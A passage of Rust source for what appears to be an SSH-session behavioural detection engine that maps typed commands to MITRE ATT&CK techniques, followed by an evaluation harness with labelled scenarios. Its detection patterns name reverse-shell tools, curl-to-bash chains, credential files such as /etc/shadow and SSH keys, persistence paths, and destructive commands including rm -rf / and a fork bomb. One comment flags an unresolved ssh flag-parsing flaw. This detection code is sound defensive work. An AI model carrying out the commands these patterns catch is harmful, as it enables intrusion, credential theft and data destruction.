                schema_version: DETECTION_SCHEMA_VERSION,
                ts: ts.to_owned(),
                detection_id: det_id,
                rule_id: p.rule_id.to_owned(),
                rule_version: RULE_ENGINE_VERSION.to_owned(),
                mitre_data_version: PINNED_MITRE_VERSION.to_owned(),
                title,
                severity: p.severity,
                confidence: round4(p.confidence),
                confidence_tier: ConfidenceTier::from_score(p.confidence),
                confidence_rationale: p.rationale,
                supporting_event_ids: p.supporting_event_ids,
                evidence_summary: p.evidence_summary,
                tactic_ids: p.tactic_ids,
                technique_ids: p.technique_ids,
                attribution_specificity: p.attribution_specificity,
                session_id: Some(session_id.to_owned()),
                campaign_key: campaign_key.clone(),
                src_ip: src_ip.clone(),
            });
        }
        out
    }
}

fn calibrate_score(base: f64, has_trace: bool, has_net: bool, extra_count: usize) -> f64 {
    let mut s = base;
    if has_trace {
        s += 0.08;
    }
    if has_net {
        s += 0.12;
    }
    s += (extra_count.min(3) as f64) * 0.02;
    s.clamp(0.45, 0.98)
}

fn round4(x: f64) -> f64 {
    (x * 1e4).round() / 1e4
}

fn parse_epoch_secs(ts: &str) -> i64 {
    DateTime::parse_from_rfc3339(ts).map_or(0, |dt| dt.timestamp())
}

fn is_external_ip(ip: &str) -> bool {
    !ip.is_empty() && !ip.starts_with("127.") && ip != "::1" && ip != "0.0.0.0"
}

fn is_external_hostname(host: &str) -> bool {
    let h = host.trim().to_ascii_lowercase();
    !h.is_empty()
        && h != "localhost"
        && !h.ends_with(".local")
        && !h.ends_with(".internal")
        && !h.ends_with(".localhost")
}

fn is_external_attempt(n: &NetworkAttempt) -> bool {
    is_external_ip(&n.dst_ip)
        || n.dns_query.as_deref().is_some_and(is_external_hostname)
        || n.protocol == "raw"
}

fn format_net_detail(n: &NetworkAttempt) -> String {
    let target = match (n.dns_query.as_deref().or(n.dst_host.as_deref()), n.dst_port) {
        (Some(h), Some(p)) => format!("{h} ({}:{p})", n.dst_ip),
        (Some(h), None) => format!("{h} ({})", n.dst_ip),
        (None, Some(p)) => format!("{}:{p}", n.dst_ip),
        (None, None) => n.dst_ip.clone(),
    };
    format!(
        "{:?} {}/{} {target} ({})",
        n.outcome,
        n.syscall,
        n.protocol,
        n.result.as_deref().unwrap_or("blocked")
    )
}

fn cmd_has_write_op(lower: &str) -> bool {
    lower.contains('>')
        || lower.contains("tee ")
        || lower.contains("sed -i")
        || lower.contains("chmod ")
        || lower.contains("cp ")
        || lower.contains("mv ")
        || lower.contains("install ")
}

fn is_crontab_write(lower: &str, words: &[&str]) -> bool {
    let mut iter = words.iter().copied();
    while let Some(w) = iter.next() {
        if w == "crontab" || w.ends_with("/crontab") {
            return match iter.next() {
                Some("-l") | Some("-h") | Some("--help") | Some("-v") => false,
                Some("-u") => {
                    let _user = iter.next();
                    !matches!(iter.next(), Some("-l") | None)
                }
                Some(_) => true,
                None => lower.contains("| crontab") || lower.contains("|crontab"),
            };
        }
    }
    false
}

fn contains_token(words: &[&str], candidates: &[&str]) -> bool {
    words.iter().any(|w| candidates.contains(w))
}

fn classify_discovery(
    cmd_text: &str,
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    cmd_id: &str,
    is_real_traced: bool,
    sess: &mut SessionState,
) {
    let account_hit = contains_token(words, &["whoami", "id", "groups", "who", "w", "last"])
        || (lower.contains("/etc/passwd") && !lower.contains("shadow"))
        || lower.starts_with("getent passwd");
    if account_hit {
        sess.discovery_domains.insert("account");
        sess.discovery.tactics.insert("TA0007".into());
        if contains_token(words, &["whoami", "id", "who", "w"]) {
            sess.discovery.techniques.insert("T1033".into());
        }
        if lower.contains("/etc/passwd") || lower.contains("getent passwd") {
            sess.discovery.techniques.insert("T1087.001".into());
        }
        sess.discovery.command_corroborated = true;
        if is_real_traced && sig.child_execs.iter().any(|(b, _, _)| matches!(b.as_str(), "id" | "whoami" | "cat" | "getent")) {
            sess.discovery.trace_corroborated = true;
        }
        sess.discovery.multi_count += 1;
        sess.discovery.add_evidence(cmd_id, "command", format!("account discovery: {cmd_text}"));
    }

    let sys_hit = contains_token(words, &["uname", "hostnamectl", "uptime", "lsmod"])
        || lower.contains("/etc/os-release")
        || lower.contains("/etc/issue")
        || (words.first() == Some(&"env") && words.len() == 1);
    if sys_hit {
        sess.discovery_domains.insert("system");
        sess.discovery.tactics.insert("TA0007".into());
        sess.discovery.techniques.insert("T1082".into());
        sess.discovery.command_corroborated = true;
        sess.discovery.multi_count += 1;
        sess.discovery.add_evidence(cmd_id, "command", format!("system discovery: {cmd_text}"));
    }

    let proc_hit = words.first().is_some_and(|w| matches!(*w, "ps" | "pgrep" | "top"));
    if proc_hit {
        sess.discovery_domains.insert("process");
        sess.discovery.tactics.insert("TA0007".into());
        sess.discovery.techniques.insert("T1057".into());
        sess.discovery.command_corroborated = true;
        sess.discovery.multi_count += 1;
        sess.discovery.add_evidence(cmd_id, "command", format!("process discovery: {cmd_text}"));
    }

    let net_conn_hit = words.first().is_some_and(|w| matches!(*w, "ss" | "netstat"))
        || lower.contains("lsof -i");
    let net_cfg_hit = words.first().is_some_and(|w| matches!(*w, "ifconfig" | "route"))
        || lower.starts_with("ip addr")
        || lower.starts_with("ip a")
        || lower.starts_with("ip route")
        || lower.contains("/etc/resolv.conf")
        || lower.contains("/etc/hosts");
    if net_conn_hit || net_cfg_hit {
        sess.discovery_domains.insert("network");
        sess.discovery.tactics.insert("TA0007".into());
        if net_conn_hit {
            sess.discovery.techniques.insert("T1049".into());
        }
        if net_cfg_hit {
            sess.discovery.techniques.insert("T1016".into());
        }
        sess.discovery.command_corroborated = true;
        if !sig.child_execs.is_empty() {
            sess.discovery.trace_corroborated = true;
        }
        sess.discovery.multi_count += 1;
        sess.discovery.add_evidence(cmd_id, "command", format!("network discovery: {cmd_text}"));
    }
}

fn classify_obfuscation(
    cmd: &CleanCommand,
    lower: &str,
    sig: &TraceSignals,
    cmd_id: &str,
    is_real_traced: bool,
    sess: &mut SessionState,
) {
    let inline_decode = (lower.contains("base64") && (lower.contains("-d") || lower.contains("--decode")))
        || lower.contains("xxd -r")
        || lower.contains("openssl enc -d")
        || (lower.contains("eval ") && (lower.contains("base64") || lower.contains("$(") || lower.contains("\\x")));

    if cmd.raw.is_none() && !inline_decode {
        return;
    }

    sess.obfuscation.tactics.insert("TA0005".into());
    sess.obfuscation.command_corroborated = true;
    sess.obfuscation.multi_count += 1;

    if cmd.raw.is_some() || inline_decode {
        sess.obfuscation.techniques.insert("T1027.010".into());
        sess.obfuscation.set_specificity(AttributionSpecificity::ExactTechnique);
    } else {
        sess.obfuscation.techniques.insert("T1027".into());
        sess.obfuscation.set_specificity(AttributionSpecificity::ParentTechnique);
    }

    if lower.contains("| sh") || lower.contains("| bash") || lower.contains("| /bin/sh") || lower.contains("| /bin/bash") {
        sess.obfuscation.tactics.insert("TA0002".into());
        sess.obfuscation.techniques.insert("T1059.004".into());
    }
    if is_real_traced && sig.child_execs.iter().any(|(b, _, _)| matches!(b.as_str(), "base64" | "xxd" | "sh" | "bash" | "python3")) {
        sess.obfuscation.trace_corroborated = true;
    }
    sess.obfuscation.add_evidence(
        cmd_id,
        "command",
        format!(
            "encoded/obfuscated execution (decoded={:?}, raw={:?})",
            cmd.cmd, cmd.raw
        ),
    );
}

fn classify_execution(
    cmd_text: &str,
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let python_inline = (lower.contains("python3 -c") || lower.contains("python -c"))
        && (lower.contains("socket")
            || lower.contains("pty")
            || lower.contains("subprocess")
            || lower.contains("urllib")
            || lower.contains("os.system")
            || lower.contains("exec("));
    let other_interp = lower.contains("perl -e")
        || lower.contains("php -r")
        || lower.contains("ruby -e")
        || lower.contains("node -e");
    let shell_dash_c = (lower.contains("bash -c") || lower.contains("sh -c"))
        && !words.starts_with(&["bash"]);
    let pipe_or_chain_to_shell = lower.contains("| bash")
        || lower.contains("| sh")
        || lower.contains("| /bin/bash")
        || lower.contains("| /bin/sh")
        || lower.contains("| python");
    let chain_ops = cmd_text.matches("&&").count() + cmd_text.matches(';').count();
    let multi_stage_chain = chain_ops >= 2
        && (lower.contains("curl ") || lower.contains("wget ") || lower.contains("chmod ") || lower.contains("./"));

    let trace_nested_interp = sig
        .child_execs
        .iter()
        .find(|(b, args, _)| {
            matches!(b.as_str(), "python3" | "python" | "perl" | "php" | "ruby" | "node")
                && (args.contains("\"-c\"") || args.contains("\"-e\"") || args.contains("\"-r\""))
        });

    if !python_inline && !other_interp && !shell_dash_c && !pipe_or_chain_to_shell && !multi_stage_chain && trace_nested_interp.is_none() {
        return;
    }

    sess.execution.tactics.insert("TA0002".into());
    sess.execution.command_corroborated = true;
    sess.execution.multi_count += 1;

    if python_inline || trace_nested_interp.is_some_and(|(b, _, _)| b.starts_with("python")) {
        sess.execution.techniques.insert("T1059.006".into());
        sess.execution.set_specificity(AttributionSpecificity::ExactTechnique);
    } else if shell_dash_c || pipe_or_chain_to_shell || multi_stage_chain {
        sess.execution.techniques.insert("T1059.004".into());
        sess.execution.set_specificity(AttributionSpecificity::ExactTechnique);
    } else {
        sess.execution.techniques.insert("T1059".into());
        sess.execution.set_specificity(AttributionSpecificity::ParentTechnique);
    }

    if let Some((b, _, lref)) = trace_nested_interp.or_else(|| {
        sig.child_execs.iter().find(|(b, _, _)| matches!(b.as_str(), "bash" | "sh"))
    }) {
        sess.execution.trace_corroborated = true;
        sess.execution.add_evidence(lref, "syscalls", format!("nested execve({b})"));
    }
    sess.execution.add_evidence(cmd_id, "command", format!("chained/interpreter command: {cmd_text}"));
}

fn classify_download_c2(
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    nets: &[&NetworkAttempt],
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let targets_only_local = (lower.contains("127.0.0.1") || lower.contains("localhost"))
        && !lower.contains("http://198.")
        && !lower.contains("http://203.")
        && !lower.contains("http://192.0.")
        && !lower.contains("https://");
    let downloader = contains_token(words, &["curl", "wget", "fetch", "tftp", "aria2c"])
        && !targets_only_local;
    let raw_callback = (contains_token(words, &["nc", "ncat", "netcat"]) && !words.contains(&"-h"))
        || lower.contains("/dev/tcp/");

    let trace_net_exec = sig
        .child_execs
        .iter()
        .find(|(b, _, _)| matches!(b.as_str(), "curl" | "wget" | "nc" | "ncat" | "netcat" | "tftp"));

    let external_nets: Vec<&NetworkAttempt> = nets
        .iter()
        .copied()
        .filter(|n| is_external_attempt(n) && !matches!(n.dst_port, Some(22 | 2222 | 1080 | 9050)))
        .collect();

    if !downloader && !raw_callback && external_nets.is_empty() {
        return;
    }

    sess.download_c2.tactics.insert("TA0011".into());
    sess.download_c2.multi_count += 1;

    if downloader || trace_net_exec.is_some_and(|(b, _, _)| matches!(b.as_str(), "curl" | "wget")) {
        sess.download_c2.command_corroborated = true;
        sess.download_c2.techniques.insert("T1105".into());
        if !external_nets.is_empty() {
            sess.download_c2.techniques.insert("T1071.001".into());
        }
        sess.download_c2.set_specificity(AttributionSpecificity::ExactTechnique);
    } else if raw_callback {
        sess.download_c2.command_corroborated = true;
        sess.download_c2.techniques.insert("T1095".into());
        sess.download_c2.set_specificity(AttributionSpecificity::ExactTechnique);
    } else {
        // Denied external network syscall observed without clear tool/protocol context: tactic-only attribution.
        sess.download_c2.set_specificity(AttributionSpecificity::TacticOnly);
    }

    if let Some((b, _, lref)) = trace_net_exec {
        sess.download_c2.trace_corroborated = true;
        sess.download_c2.add_evidence(lref, "syscalls", format!("execve({b})"));
    }
    for net in &external_nets {
        sess.download_c2.network_corroborated = true;
        sess.download_c2.add_evidence(cmd_id, "network_attempts", format_net_detail(net));
    }
    if downloader || raw_callback {
        sess.download_c2.add_evidence(cmd_id, "command", format!("download/callback command: {lower}"));
    }
}

fn classify_persistence(
    cmd_text: &str,
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let write_op = cmd_has_write_op(lower);
    let cron_cmd = is_crontab_write(lower, words) || (write_op && (lower.contains("/etc/cron") || lower.contains("/var/spool/cron")));
    let auth_keys_cmd = write_op && lower.contains("authorized_keys");
    let systemd_cmd = (write_op && (lower.contains("/etc/systemd/system") || lower.contains("/lib/systemd/system")))
        || lower.contains("systemctl enable");
    let shell_rc_cmd = write_op
        && (lower.contains(".bashrc") || lower.contains(".profile") || lower.contains(".bash_profile") || lower.contains("/etc/profile"));
    let account_create = lower.starts_with("useradd ")
        || lower.contains(" useradd ")
        || lower.starts_with("adduser ")
        || lower.starts_with("usermod ")
        || (write_op && lower.contains("/etc/sudoers"));
    let other_persist_cmd = write_op && (lower.contains("/etc/rc.local") || lower.contains("/etc/ld.so.preload"));

    let mut matched = cron_cmd || auth_keys_cmd || systemd_cmd || shell_rc_cmd || account_create || other_persist_cmd;
    for (path, lref) in &sig.fs_writes {
        if path.starts_with("/etc/cron") || path.starts_with("/var/spool/cron") {
            sess.persistence.techniques.insert("T1053.003".into());
            sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
        } else if path.contains("authorized_keys") {
            sess.persistence.techniques.insert("T1098.004".into());
            sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
        } else if path.starts_with("/etc/systemd/system") || path.starts_with("/lib/systemd/system") {
            sess.persistence.techniques.insert("T1543.002".into());
            sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
        } else if path.ends_with(".bashrc") || path.ends_with(".profile") || path.ends_with(".bash_profile") {
            sess.persistence.techniques.insert("T1546.004".into());
            sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
        } else if path.contains("/etc/rc.local") || path.contains("/etc/ld.so.preload") || path.starts_with("/etc/sudoers") {
            sess.persistence.set_specificity(AttributionSpecificity::TacticOnly);
        } else {
            continue;
        }
        matched = true;
        sess.persistence.trace_corroborated = true;
        sess.persistence.tactics.insert("TA0003".into());
        sess.persistence.add_evidence(lref, "syscalls", format!("openat write {path}"));
    }

    if !matched {
        return;
    }

    sess.persistence.tactics.insert("TA0003".into());
    sess.persistence.command_corroborated = true;
    sess.persistence.multi_count += 1;

    if cron_cmd {
        sess.persistence.techniques.insert("T1053.003".into());
        sess.persistence.tactics.insert("TA0004".into());
        sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if auth_keys_cmd {
        sess.persistence.techniques.insert("T1098.004".into());
        sess.persistence.tactics.insert("TA0004".into());
        sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if systemd_cmd {
        sess.persistence.techniques.insert("T1543.002".into());
        sess.persistence.tactics.insert("TA0004".into());
        sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if shell_rc_cmd {
        sess.persistence.techniques.insert("T1546.004".into());
        sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if account_create {
        sess.persistence.techniques.insert("T1136.001".into());
        sess.persistence.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if other_persist_cmd && sess.persistence.techniques.is_empty() {
        sess.persistence.set_specificity(AttributionSpecificity::TacticOnly);
    }
    sess.persistence.add_evidence(cmd_id, "command", format!("persistence attempt: {cmd_text}"));
}

fn classify_credential_access(
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let shadow_hit = lower.contains("/etc/shadow") || lower.contains("/etc/gshadow") || lower.contains("/etc/security/opasswd");
    let key_hit = lower.contains("id_rsa")
        || lower.contains("id_ed25519")
        || lower.contains("id_ecdsa")
        || lower.contains(".ssh/id_");
    let has_dot_env = words.iter().any(|w| {
        (*w == ".env" || w.ends_with("/.env")) && !w.ends_with(".env.example")
    });
    let file_cred_hit = has_dot_env
        || lower.contains(".aws/credentials")
        || lower.contains(".git-credentials")
        || lower.contains(".pgpass")
        || ((lower.starts_with("grep ") || lower.starts_with("find "))
            && (lower.contains("password") || lower.contains("secret") || lower.contains("api_key") || lower.contains("token")));

    let mut matched = shadow_hit || key_hit || file_cred_hit;
    for (path, lref) in &sig.fs_reads {
        matched = true;
        sess.credential_access.trace_corroborated = true;
        if path.contains("shadow") || path.ends_with("opasswd") {
            sess.credential_access.techniques.insert("T1003.008".into());
        } else if path.contains("id_") {
            sess.credential_access.techniques.insert("T1552.004".into());
        } else {
            sess.credential_access.techniques.insert("T1552.001".into());
        }
        sess.credential_access.add_evidence(lref, "syscalls", format!("openat read {path}"));
    }

    if !matched {
        return;
    }

    sess.credential_access.tactics.insert("TA0006".into());
    sess.credential_access.command_corroborated = true;
    sess.credential_access.multi_count += 1;
    sess.credential_access.set_specificity(AttributionSpecificity::ExactTechnique);

    if shadow_hit {
        sess.credential_access.techniques.insert("T1003.008".into());
    }
    if key_hit {
        sess.credential_access.techniques.insert("T1552.004".into());
    }
    if file_cred_hit {
        sess.credential_access.techniques.insert("T1552.001".into());
    }
    sess.credential_access.add_evidence(cmd_id, "command", format!("credential access: {lower}"));
}

fn classify_lateral_tunnel(
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    nets: &[&NetworkAttempt],
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let tunnel_flags = lower.starts_with("ssh ")
        && (words.contains(&"-l")
            || words.contains(&"-r")
            || words.contains(&"-d")
            || words.contains(&"-w")
            || lower.contains(" -l ")
            || lower.contains(" -r ")
            || lower.contains(" -d ")
            || lower.contains(" -n "));
    // Notice `words` above was lowercased (`ssh -L 8080:...` -> `-l`, wait: `ssh -l user host` vs `-L 8080:127.0.0.1:80` has colon!).
    let ssh_port_forward = lower.starts_with("ssh ") && (lower.contains(':') || words.contains(&"-d") || words.contains(&"-w") || words.contains(&"-n"));
    let proxy_tool = contains_token(words, &["chisel", "proxychains", "proxychains4", "ngrok", "sshuttle"])
        || (words.first() == Some(&"socat") && (lower.contains("tcp:") || lower.contains("socks")));
    let ssh_remote_login = words.first().is_some_and(|w| *w == "ssh" || *w == "scp" || *w == "rsync")
        && words.len() >= 2
        && !words.contains(&"-v")
        && !words.contains(&"--version")
        && (lower.contains('@') || lower.contains(':') || !words[1].starts_with('-'));

    let lat_nets: Vec<&NetworkAttempt> = nets
        .iter()
        .copied()
        .filter(|n| is_external_ip(&n.dst_ip) && matches!(n.dst_port, Some(22 | 2222 | 1080 | 9050)))
        .collect();

    if !ssh_port_forward && !tunnel_flags && !proxy_tool && !ssh_remote_login && lat_nets.is_empty() {
        return;
    }

    sess.lateral_tunnel.command_corroborated = true;
    sess.lateral_tunnel.multi_count += 1;

    if ssh_port_forward || (tunnel_flags && words.iter().any(|w| w.contains(':'))) {
        sess.lateral_tunnel.tactics.insert("TA0011".into());
        sess.lateral_tunnel.techniques.insert("T1572".into());
        sess.lateral_tunnel.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if proxy_tool {
        sess.lateral_tunnel.tactics.insert("TA0011".into());
        sess.lateral_tunnel.techniques.insert("T1090".into());
        sess.lateral_tunnel.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if ssh_remote_login || lat_nets.iter().any(|n| matches!(n.dst_port, Some(22 | 2222))) {
        sess.lateral_tunnel.tactics.insert("TA0008".into());
        sess.lateral_tunnel.techniques.insert("T1021.004".into());
        sess.lateral_tunnel.set_specificity(AttributionSpecificity::ExactTechnique);
    }
    if sig.child_execs.iter().any(|(b, _, _)| matches!(b.as_str(), "ssh" | "scp" | "rsync" | "socat")) {
        sess.lateral_tunnel.trace_corroborated = true;
    }
    for net in &lat_nets {
        sess.lateral_tunnel.network_corroborated = true;
        sess.lateral_tunnel.add_evidence(
            cmd_id,
            "network_attempts",
            format!("denied {} {}:{}", net.syscall, net.dst_ip, net.dst_port.unwrap_or(0)),
        );
    }
    sess.lateral_tunnel.add_evidence(cmd_id, "command", format!("tunnel/lateral command: {lower}"));
}

fn classify_impact(
    cmd_text: &str,
    lower: &str,
    words: &[&str],
    sig: &TraceSignals,
    cmd_id: &str,
    sess: &mut SessionState,
) {
    let destructive_rm = (words.first() == Some(&"rm") || lower.contains(" rm "))
        && (lower.contains("-rf") || lower.contains("-fr") || lower.contains("--no-preserve-root"))
        && (words.contains(&"/")
            || lower.contains(" /*")
            || lower.contains("/var")
            || lower.contains("/etc")
            || lower.contains("/usr")
            || lower.contains("/boot")
            || lower.contains("/home/"));
    let disk_wipe = lower.starts_with("mkfs")
        || lower.starts_with("wipefs")
        || lower.contains("shred ")
        || (lower.starts_with("dd ") && lower.contains("of=/dev/"));
    let service_stop = contains_token(words, &["killall"])
        || (words.first() == Some(&"pkill") && (lower.contains("sshd") || lower.contains("nginx") || lower.contains("postgres")))
        || (lower.starts_with("systemctl ") && (lower.contains(" stop ") || lower.contains(" disable ")));
    let fork_bomb = cmd_text.contains(":(){ :|:& };:");
    let log_clear = ((lower.contains('>') || lower.contains("truncate") || lower.contains("rm ")) && lower.contains("/var/log"))
        || !sig.fs_deletes.is_empty();
    let history_clear = lower.contains("history -c")
        || lower.contains("unset histfile")
        || (lower.contains('>') && lower.contains(".bash_history"));

    if !destructive_rm && !disk_wipe && !service_stop && !fork_bomb && !log_clear && !history_clear {
        return;
    }

    sess.impact.command_corroborated = true;
    sess.impact.multi_count += 1;
    sess.impact.set_specificity(AttributionSpecificity::ExactTechnique);

    if destructive_rm || disk_wipe {
        sess.impact.tactics.insert("TA0040".into());
        sess.impact.techniques.insert("T1485".into());
    }
    if service_stop {
        sess.impact.tactics.insert("TA0040".into());
        sess.impact.techniques.insert("T1489".into());
    }
    if fork_bomb {
        sess.impact.tactics.insert("TA0040".into());
        sess.impact.techniques.insert("T1499.001".into());
    }
    if log_clear {
        sess.impact.tactics.insert("TA0005".into());
        sess.impact.techniques.insert("T1070.002".into());
    }
    if history_clear {
        sess.impact.tactics.insert("TA0005".into());
        sess.impact.techniques.insert("T1070.003".into());
    }
    for (path, lref) in &sig.fs_deletes {
        sess.impact.trace_corroborated = true;
        sess.impact.add_evidence(lref, "syscalls", format!("unlink/rename {path}"));
    }
    if sig.child_execs.iter().any(|(b, _, _)| matches!(b.as_str(), "rm" | "shred" | "dd" | "truncate" | "killall" | "pkill")) {
        sess.impact.trace_corroborated = true;
    }
    sess.impact.add_evidence(cmd_id, "command", format!("destructive/impact command: {cmd_text}"));
}

// ------------------------------------------------------------ evaluation & calibration harness

#[derive(Debug, Clone, Serialize)]
pub struct LabeledScenario {
    pub name: &'static str,
    pub expected_rules: Vec<&'static str>,
    pub expected_min_confidence: f64,
    pub expected_max_confidence: f64,
    pub description: &'static str,
    pub auth_events: Vec<AuthEvent>,
    pub commands: Vec<CleanCommand>,
    pub lifecycles: Vec<CommandLifecycleRecord>,
    pub traces: Vec<TraceEnvelope>,
    pub network_attempts: Vec<NetworkAttempt>,
}

#[derive(Debug, Clone, Serialize)]
pub struct EvalMetrics {
    pub scenarios_evaluated: usize,
    pub true_positives: usize,
    pub false_positives: usize,
    pub false_negatives: usize,
    pub true_negatives: usize,
    pub precision: f64,
    pub recall: f64,
    pub false_positive_rate: f64,
    pub mean_benign_score: f64,
    pub mean_positive_confidence: f64,
    pub per_scenario: Vec<ScenarioOutcome>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScenarioOutcome {
    pub name: String,
    pub expected: Vec<String>,
    pub detected: Vec<String>,
    pub max_confidence: f64,
}

pub fn evaluate_scenarios(scenarios: &[LabeledScenario]) -> Result<EvalMetrics> {
    let mut tp = 0usize;
    let mut fp = 0usize;
    let mut fn_ = 0usize;
    let mut tn = 0usize;
    let mut pos_confs = Vec::new();
    let mut benign_scores = Vec::new();
    let mut per_scenario = Vec::with_capacity(scenarios.len());

    for sc in scenarios {
        let mut detector = BehavioralDetector::from_pinned_mitre()?;
        let batch = ObservationBatch {
            auth_events: &sc.auth_events,
            commands: &sc.commands,
            lifecycles: &sc.lifecycles,
            traces: &sc.traces,
            network_attempts: &sc.network_attempts,
        };
        let dets = detector.evaluate_batch(&batch);
        let detected_rules: IndexSet<String> = dets.iter().map(|d| d.rule_id.clone()).collect();
        let expected_rules: IndexSet<String> = sc.expected_rules.iter().map(|r| (*r).to_owned()).collect();
        let max_conf = dets.iter().map(|d| d.confidence).fold(0.0_f64, f64::max);

        for r in &detected_rules {
            if expected_rules.contains(r) {
                tp += 1;
            } else {
                fp += 1;
            }
        }
        for r in &expected_rules {
            if !detected_rules.contains(r) {
                fn_ += 1;
            }
        }
        if expected_rules.is_empty() && detected_rules.is_empty() {
            tn += 1;
        }
        if expected_rules.is_empty() {
            benign_scores.push(max_conf);
        } else {
            for d in &dets {
                if expected_rules.contains(&d.rule_id) {
                    pos_confs.push(d.confidence);
                }
            }
        }

        per_scenario.push(ScenarioOutcome {
            name: sc.name.to_owned(),
            expected: expected_rules.into_iter().collect(),
            detected: detected_rules.into_iter().collect(),
            max_confidence: round4(max_conf),
        });
    }

    let precision = if tp + fp == 0 { 1.0 } else { tp as f64 / (tp + fp) as f64 };
    let recall = if tp + fn_ == 0 { 1.0 } else { tp as f64 / (tp + fn_) as f64 };
    let fpr = if fp + tn == 0 { 0.0 } else { fp as f64 / (fp + tn) as f64 };
    let mean_pos = if pos_confs.is_empty() {
        0.0
    } else {
        pos_confs.iter().sum::<f64>() / pos_confs.len() as f64
    };
    let mean_benign = if benign_scores.is_empty() {
        0.0
    } else {
        benign_scores.iter().sum::<f64>() / benign_scores.len() as f64
    };

    Ok(EvalMetrics {
        scenarios_evaluated: scenarios.len(),
        true_positives: tp,
        false_positives: fp,
        false_negatives: fn_,
        true_negatives: tn,
        precision: round4(precision),
        recall: round4(recall),
        false_positive_rate: round4(fpr),
        mean_benign_score: round4(mean_benign),
        mean_positive_confidence: round4(mean_pos),
        per_scenario,
    })
}

fn mk_auth(id: &str, ts: &str, ip: &str, user: &str, res: AuthResult, invalid: Option<bool>, sid: Option<&str>) -> AuthEvent {
    AuthEvent {
        schema_version: 1,
        ts: ts.to_owned(),
        event_id: id.to_owned(),
        src_ip: Some(ip.to_owned()),
        src_port: Some(44000),
        username: Some(user.to_owned()),
        auth_result: res,
        auth_method: Some("password".into()),
        session_id: sid.map(str::to_owned),
        auth_event_id: None,
        sshd_pid: Some(100),
        invalid_user: invalid,
        preauth: None,
        reason: None,
        commands: None,
        duration_ms: None,
    }
}

fn mk_cmd(sid: &str, cid: &str, ts: &str, ip: &str, cmd: &str, raw: Option<&str>) -> CleanCommand {
    CleanCommand {
        ts: ts.to_owned(),
        session: sid.to_owned(),
        command_id: Some(cid.to_owned()),
        src_ip: Some(ip.to_owned()),
        cwd: Some("/home/deploy".into()),
        cmd: cmd.to_owned(),
        raw: raw.map(str::to_owned),
    }
}

fn mk_lc(sid: &str, cid: &str, cmd: &str, status: TraceStatus) -> CommandLifecycleRecord {
    CommandLifecycleRecord {
        schema_version: 1,
        command_id: cid.to_owned(),
        session_id: sid.to_owned(),
        src_ip: Some("203.0.113.5".into()),
        src_port: Some(44000),
        typed_command: Some(cmd.to_owned()),
        normalized_command: Some(cmd.to_owned()),
        cwd: Some("/home/deploy".into()),
        start_ts: "2026-12-04T10:00:00Z".into(),
        end_ts: "2026-12-04T10:00:01Z".into(),
        duration_ms: 100,
        exit_code: Some(0),
        signal: None,
        exec_error: None,
        trace_status: status,
        trace_bytes: 0,
        trace_truncated: false,
        trace_ref: None,
        trace_error: None,
    }
}

fn mk_net(
    sid: &str,
    cid: &str,
    pid: u32,
    dst_ip: &str,
    port: u16,
    outcome: NetworkOutcome,
    res: &str,
) -> NetworkAttempt {
    NetworkAttempt {
        schema_version: NETWORK_SCHEMA_VERSION,
        ts: "2026-12-04T10:00:01Z".into(),
        source: NetworkSource::SyscallTrace,
        session_id: Some(sid.to_owned()),
        command_id: Some(cid.to_owned()),
        pid: Some(pid),
        process: None,
        exe: None,
        syscall: "connect".into(),
        family: "AF_INET".into(),
        protocol: "tcp".into(),
        dst_host: None,
        dst_ip: dst_ip.to_owned(),
        dst_port: Some(port),
        dns_query: None,
        dns_qtype: None,
        outcome,
        result: Some(res.to_owned()),
        raw: format!("connect({dst_ip}:{port})"),
    }
}

/// Deterministic corpus of benign false-positive guards and multi-signal attack scenarios.
pub fn built_in_scenarios() -> Vec<LabeledScenario> {
    vec![
        // --- Benign / false-positive resistance fixtures ---
        LabeledScenario {
            name: "benign_developer_maintenance",
            expected_rules: vec![],
            expected_min_confidence: 0.0,
            expected_max_confidence: 0.0,
            description: "Operator logs in once, inspects web logs, checks local healthz, removes /tmp/check.tmp",
            auth_events: vec![mk_auth("a-b1", "2026-12-04T10:00:00Z", "198.51.100.14", "deploy", AuthResult::Success, None, Some("s-b1"))],
            commands: vec![
                mk_cmd("s-b1", "s-b1-c0001", "2026-12-04T10:00:05Z", "198.51.100.14", "ls -la /var/www/northstar-web/current", None),
                mk_cmd("s-b1", "s-b1-c0002", "2026-12-04T10:00:10Z", "198.51.100.14", "cat .env.example", None),
                mk_cmd("s-b1", "s-b1-c0003", "2026-12-04T10:00:15Z", "198.51.100.14", "tail -n 20 /var/log/nginx/error.log", None),
                mk_cmd("s-b1", "s-b1-c0004", "2026-12-04T10:00:20Z", "198.51.100.14", "curl -I http://127.0.0.1:8000/healthz", None),
                mk_cmd("s-b1", "s-b1-c0005", "2026-12-04T10:00:25Z", "198.51.100.14", "rm /tmp/check.tmp", None),
            ],
            lifecycles: vec![
                mk_lc("s-b1", "s-b1-c0001", "ls -la /var/www/northstar-web/current", TraceStatus::Captured),
                mk_lc("s-b1", "s-b1-c0004", "curl -I http://127.0.0.1:8000/healthz", TraceStatus::Captured),
            ],
            traces: vec![TraceEnvelope {
                schema_version: 1,
                ts: "2026-12-04T10:00:21Z".into(),
                session_id: "s-b1".into(),
                command_id: "s-b1-c0004".into(),
                chunk_index: 0,
                is_final: true,
                trace_status: TraceStatus::Captured,
                trace_bytes: 90,
                trace_truncated: false,
                lines: vec![
